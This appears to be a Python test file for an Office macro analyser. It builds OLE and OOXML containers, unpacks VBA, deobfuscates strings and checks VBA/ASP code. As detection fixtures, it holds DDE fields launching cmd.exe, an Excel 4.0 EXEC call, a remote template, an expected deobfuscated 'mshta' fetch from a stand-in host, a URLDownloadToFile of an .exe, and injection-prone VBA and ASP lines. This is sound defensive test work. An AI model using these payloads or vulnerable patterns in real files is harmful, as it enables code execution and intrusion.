"""문서 속 매크로 살펴보기와 VBA 코드 검사를 확인한다. 진짜 문서와 견주는 일은 olevba로 따로 했고, 여기서는 작은 묶음 파일을 직접 만들어 읽는다."""

import base64
import io
import random
import struct
import time
import zipfile
import zlib

import pytest

from lab import code_vba
from lab.any_tool import tool_for_file, tool_for_text
from lab.app import create_app
from lab.code_check import SAMPLES, check_code
from lab.macro_tool import SAMPLE, fold, look_document, look_text
from lab.ole_read import MAGIC, Ole
from lab.vba_read import read_macros, split_lines, unpack

SECRET = "Zq7CanaryX9k2Lm4"


def ole(files):
    """{("폴더", "이름"): 내용}으로 묶음 파일을 만든다. 4096바이트보다 작은 것은 작은 칸에 넣는다."""
    names, small, blocks, chains = [("Root Entry",)], b"", [], []

    def put(data):
        start = len(blocks)
        parts = [data[i:i + 512].ljust(512, b"\0") for i in range(0, len(data), 512)]
        blocks.extend(parts)
        chains.extend([*range(start + 1, start + len(parts)), 0xFFFFFFFE])
        return start
    for path in files:
        for n in range(1, len(path) + 1):
            if path[:n] not in names:
                names.append(path[:n])
    spots, small_next = {}, []
    for path, data in files.items():
        if len(data) >= 4096:
            spots[path] = put(data)
        else:
            count, start = max(1, -(-len(data) // 64)), len(small) // 64
            small += data.ljust(count * 64, b"\0")
            small_next += [*range(start + 1, start + count), 0xFFFFFFFE]
            spots[path] = start
    root = put(small) if small else 0xFFFFFFFE
    table = put(b"".join(struct.pack("<I", n) for n in small_next).ljust(-(-len(small_next) // 128) * 512, b"\xff")) if small_next else 0xFFFFFFFE
    rows = b""
    for i, path in enumerate(names):
        parent = path[:-1] if i else None
        after = next((j for j in range(i + 1, len(names)) if (names[j][:-1] or ("Root Entry",)) == (parent or ("Root Entry",)) and i), 0xFFFFFFFF)
        child = next((j for j in range(1, len(names)) if (names[j][:-1] or ("Root Entry",)) == path), 0xFFFFFFFF)
        title = path[-1].encode("utf-16-le")
        kind = 5 if not i else 2 if path in files else 1
        rows += title.ljust(64, b"\0") + struct.pack("<HBBIII", len(title) + 2, kind, 1, 0xFFFFFFFF, after, child) + bytes(36) + struct.pack("<IQ", root if not i else spots.get(path, 0), len(small) if not i else len(files.get(path, b"")))
    folder = put(rows.ljust(-(-len(rows) // 512) * 512, b"\0"))
    here = len(blocks)
    chains.append(0xFFFFFFFD)
    fat = b"".join(struct.pack("<I", n) for n in chains).ljust(512, b"\xff")
    assert len(fat) == 512
    head = MAGIC + bytes(16) + struct.pack("<HHHHH6xIIIIIIIIII", 0x3E, 3, 0xFFFE, 9, 6, 0, 1, folder, 0, 4096, table, 1 if small_next else 0, 0xFFFFFFFE, 0, here)
    return head.ljust(512, b"\xff") + b"".join(blocks) + fat


def pack(text):
    """MS-OVBA 압축. 되풀이를 찾지 않고 글자를 그대로 적는다."""
    data, out = text if isinstance(text, bytes) else text.encode("cp949"), b"\x01"
    for at in range(0, len(data), 3000):
        part = data[at:at + 3000]
        body = b"".join(b"\0" + part[i:i + 8] for i in range(0, len(part), 8))
        out += struct.pack("<H", 0xB000 | len(body) - 1) + body
    return out


def record(kind, body):
    return struct.pack("<HI", kind, len(body)) + body


def project(modules, root=()):
    raw = record(1, b"\1\0\0\0") + record(3, struct.pack("<H", 949)) + record(4, b"P") + struct.pack("<HIIH", 9, 4, 1, 2)
    files = {}
    for name, text in modules.items():
        raw += record(0x19, name.encode("cp949")) + record(0x1A, name.encode("cp949")) + record(0x32, name.encode("utf-16-le")) + record(0x31, struct.pack("<I", 7)) + record(0x21, b"") + record(0x2B, b"")
        files[root + ("VBA", name)] = b"compile" + (pack(text) if text is not None else b"")
    return {root + ("VBA", "dir"): pack(raw), root + ("VBA", "_VBA_PROJECT"): b"\xcc\x61", **files}


def office(parts):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as box:
        box.writestr("[Content_Types].xml", "<Types/>")
        for name, body in parts.items():
            box.writestr(name, body)
    return out.getvalue()


CODE = 'Attribute VB_Name = "모듈1"\r\nSub 인사()\r\n    MsgBox "안녕하세요"\r\nEnd Sub\r\n'
BOX = ole(project({"모듈1": CODE, "Big": "' " + "가나다라" * 2000 + "\r\n"}))


def test_unpack_examples_of_the_specification():
    assert unpack(bytes.fromhex("0119B000616263646566676800696A6B6C6D6E6F70007172737475762E")) == b"abcdefghijklmnopqrstuv."
    assert unpack(bytes.fromhex("012FB00023616161626364658266007061676869 6A013808616B6C00306D6E6F700670 1502607181001061727361 01B07576777861797A 003C")).startswith(b"#aaabcdefaaaaghijaaaaakl")
    assert unpack(bytes.fromhex("0103B002614500")) == b"a" * 73


@pytest.mark.parametrize("data", [BOX, ole(project({"모듈1": CODE}, ("Macros",))), office({"xl/vbaProject.bin": BOX}), office({"word/theme/other.bin": BOX}),
                                  b"<xml>" + base64.encodebytes(b"ActiveMime" + bytes(40) + zlib.compress(BOX)) + b"</xml>",
                                  ole({("PowerPoint Document",): b"\0" * 5000 + b"\x10\x00\x11\x10" + struct.pack("<II", 9, len(BOX)) + zlib.compress(BOX) + bytes(30)})])
def test_every_box(data):
    found = {m.name: m.text for m in read_macros(data)}
    assert found["모듈1"] == CODE.replace("\r\n", "\n")
    assert look_document(data).modules[0].name in ("모듈1", "Big")


def test_ole_reads_small_and_large():
    files = {("a",): b"x" * 10, ("b", "c"): bytes(range(256)) * 20, ("b", "d"): b"y" * 200}
    box = Ole(ole(files))
    assert {p: box.read(p) for p in box.entries} == files and box.folders == [("b",)]


def test_broken_documents():
    dice, start = random.Random(4), time.perf_counter()
    for whole in (BOX, office({"xl/vbaProject.bin": BOX})):
        for _ in range(150):
            data = bytearray(whole)
            for _ in range(dice.randrange(1, 6)):
                data[dice.randrange(len(data))] = dice.randrange(256)
            try:
                look_document(bytes(data[:dice.randrange(100, len(data) + 1)]))
            except ValueError:
                pass
    assert time.perf_counter() - start < 25


def test_no_macro_and_locked():
    assert not look_document(office({"word/document.xml": "<w:p/>"})).findings
    with pytest.raises(ValueError, match="암호"):
        look_document(ole({("EncryptedPackage",): b"x"}))
    with pytest.raises(ValueError):
        look_document(b"hello")


def test_emptied_source():
    looked = look_document(ole(project({"ThisDocument": None})))
    assert [f.title for f in looked.findings] == ["글이 비어 있는 매크로"]


@pytest.mark.parametrize("parts, title, severity", [
    ({"word/document.xml": '<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DDE</w:instrText></w:r><w:r><w:instrText xml:space="preserve">AUTO cmd.exe "/k calc"</w:instrText></w:r>'}, "DDE", "높음"),
    ({"xl/externalLinks/externalLink1.xml": '<ddeLink xmlns="x" ddeService="cmd" ddeTopic="/c calc.exe">'}, "DDE", "높음"), ({"xl/externalLinks/externalLink1.xml": '<ddeLink ddeService="MSEXCEL" ddeTopic="a.xlsx">'}, "DDE", "중간"),
    ({"word/_rels/settings.xml.rels": '<Relationship Id="r" Type="http://a/attachedTemplate" Target="https://form.example/a.dotm" TargetMode="External"/>'}, "서식을 바깥", "높음"),
    ({"xl/macrosheets/sheet1.xml": "<c><f>EXEC(&quot;calc&quot;)</f></c>"}, "Excel 4.0", "높음"), ({"xl/macrosheets/sheet1.xml": "<c><f>RETURN()</f></c>"}, "Excel 4.0", "중간"),
])
def test_without_vba(parts, title, severity):
    found = look_document(office(parts)).findings
    assert len(found) == 1 and title in found[0].title and found[0].severity == severity


def test_ordinary_template_is_quiet():
    parts = {"word/_rels/settings.xml.rels": '<Relationship Type="http://a/attachedTemplate" Target="file:///C:/Users/a/Normal.dotm" TargetMode="External"/>', "word/document.xml": "<w:instrText>PAGE</w:instrText><w:t>DDEAUTO x y</w:t>"}
    assert not look_document(office(parts)).findings


@pytest.mark.parametrize("line, solved", [
    ('x = Chr(99) & Chr$(97) & ChrW(&H6C) & "c"', 'x = "calc"'), ('x = StrReverse("cba") + "d"', 'x = "abcd"'), ('x = Replace("aXbX", "X", "")', 'x = "ab"'), ('x = "a""" & "b"', 'x = "a""b"'),
    ('x = Chr(100 - 1)', 'x = "c"'), ('x = Chr(34)', 'x = """"'), ('x = "a" & y & "b"', 'x = "a" & y & "b"'),
])
def test_fold(line, solved):
    assert fold(line)[0] == solved


def test_lines():
    assert split_lines('a = "it\'s" \' 설명\nb = 1 + _\n  2\nRem 글\nAttribute VB_Name = "x"') == [(1, 'a = "it\'s" '), (2, "b = 1 +   2")]


def test_sample():
    looked = look_text(SAMPLE)
    assert [f.severity for f in looked.findings[:2]] == ["높음"] * 2 and looked.starts == ["2줄: Document_Open"]
    assert "mshta https://price-info.example/a/invoice.hta" in looked.solved[-1][1]


@pytest.mark.parametrize("body", ['MsgBox "환영합니다"', 'Range("A1").Value = "파" & "일"', "Application.ScreenUpdating = False", 'ws.Shapes("shell").Visible = True', 'x = "a long sentence " & _\n "in two lines"'])
def test_office_work_is_quiet(body):
    found = look_text(f"Sub Workbook_Open()\n{body}\nEnd Sub").findings
    assert [f.severity for f in found] == ["낮음"]


def test_secrets_are_covered():
    text = f'Sub A()\nDbPassword = "{SECRET}"\nSheet1.Unprotect "{SECRET}"\nc.Open "Server=a;Uid=b;Pwd={SECRET};"\nEnd Sub'
    looked = look_text(text)
    assert SECRET not in str(looked) and "비밀번호" in looked.findings[0].title


def test_known_by_any_tool():
    assert tool_for_text(SAMPLE) == "macro_tool" and tool_for_text(SAMPLES["vba"]) == "code_checker"
    assert tool_for_file("a.docm", office({"word/vbaProject.bin": BOX})) == "macro_tool" and tool_for_file("a.xls", BOX) == "macro_tool"
    assert tool_for_file("a.docx", office({"word/document.xml": "x"})) == "file_tool" and tool_for_file("a.bas", SAMPLES["vba"].encode()) == "code_checker"


def test_screen():
    client = create_app(progress_path=None).test_client()
    assert client.get("/tools/macro").status_code == 200
    with client.session_transaction() as session:
        session["csrf_token"] = "t"
    assert "이어 붙여 본 글" in client.post("/tools/macro", data={"csrf_token": "t", "sample": "1"}).text
    page = client.post("/tools/macro", data={"csrf_token": "t", "file": (io.BytesIO(office({"xl/vbaProject.bin": BOX})), "a.xlsm")}).text
    assert "안녕하세요" in page and "xl/vbaProject.bin" in page


def vba(body, name="a.bas", head='Sub A(who As String, n As Long)\n', tail="\nEnd Sub\n"):
    result = check_code(head + body + tail, name)
    assert not result.error and result.lang == "vba"
    return [(i.key, i.severity) for i in sorted(result.issues, key=lambda i: i.line)]


@pytest.mark.parametrize("body, key, severity", [
    ('db.Execute "SELECT * FROM a WHERE b = \'" & who & "\'"', "sqli", "중간"), ('db.Execute "SELECT * FROM a WHERE b = " & n', "", ""), ('db.Execute "DELETE FROM a WHERE b = " & CLng(who)', "", ""),
    ('db.Execute "SELECT * FROM a WHERE b = \'" & Replace(who, "\'", "\'\'") & "\'"', "", ""), ('q = "SELECT * FROM a"\nq = q & " WHERE b LIKE \'%" & Range("B2").Value & "%\'"\nSet r = db.OpenRecordset(q)', "sqli", "중간"),
    ('db.Execute "SELECT * FROM a WHERE b = \'" & Trim(Me.txtName) & "\'"', "sqli", "중간"), ('MsgBox "SELECT * FROM a WHERE b = \'" & who & "\'"', "", ""), ('\' db.Execute "SELECT * FROM a WHERE b = \'" & who', "", ""),
    ('db.Execute "SELECT * FROM [" & who & "]"', "", ""), ('Shell "cmd /c ping " & who', "cmdi", "중간"), ('Shell "notepad.exe " & who', "", ""), ('Shell "cmd /c dir"', "", ""),
    ('web.setOption 2, 13056', "tls", "중간"), ('web.setOption 2, 0', "", ""), ('web.Option(4) = 13056', "tls", "중간"), ('web.Option(6) = False', "", ""),
    ('DbPassword = "pX93kd02ks"', "secret", "높음"), ('db.Open "Provider=SQLOLEDB;Data Source=a;Password=pX93kd02ks;"', "secret", "높음"), ('db.Open "Driver={x};Server=a;Pwd=" & p', "", ""), ('DbPassword = InputBox("암호")', "", ""),
    ('token = Int(Rnd * 1000000)', "token", "중간"), ('x = Rnd * 10', "", ""), ('URLDownloadToFile 0, "http://a.example/x.exe", t, 0, 0', "plainget", "중간"), ('URLDownloadToFile 0, "https://a.example/x.exe", t, 0, 0', "", ""),
])
def test_vba_lines(body, key, severity):
    assert vba(body) == ([(key, severity)] if key else [])


@pytest.mark.parametrize("body, key", [
    ('<%=Request.QueryString("a")%>', "xss"), ('<%=Server.HTMLEncode(Request("a"))%>', ""), ('<% x = Request("a") : Response.Write x %>', "xss"), ('<%=Request.ServerVariables("SERVER_NAME")%>', ""),
    ('<% conn.Execute "UPDATE a SET b = " & Request("b") & " WHERE c = 1" %>', "sqli"), ('<% conn.Execute "UPDATE a SET b = " & CLng(Request("b")) & " WHERE c = 1" %>', ""), ('<% Execute("x = " & Request("a")) %>', "code"), ('<p>Request("a")</p>', ""),
])
def test_old_asp(body, key):
    assert vba(body, "a.asp", '<%@ Language="VBScript" %>\n', "") == ([(key, "높음")] if key else [])


def test_good_examples_are_quiet():
    for key, good in code_vba.GOOD.items():
        assert vba(good) == [], key


def test_asp_line_numbers():
    result = check_code('<%@ Language=VBScript %>\n<p>\n<%\nx = 1\n%>\n<b><%=Request("a")%></b>\n', "a.asp")
    assert [i.line for i in result.issues] == [6]
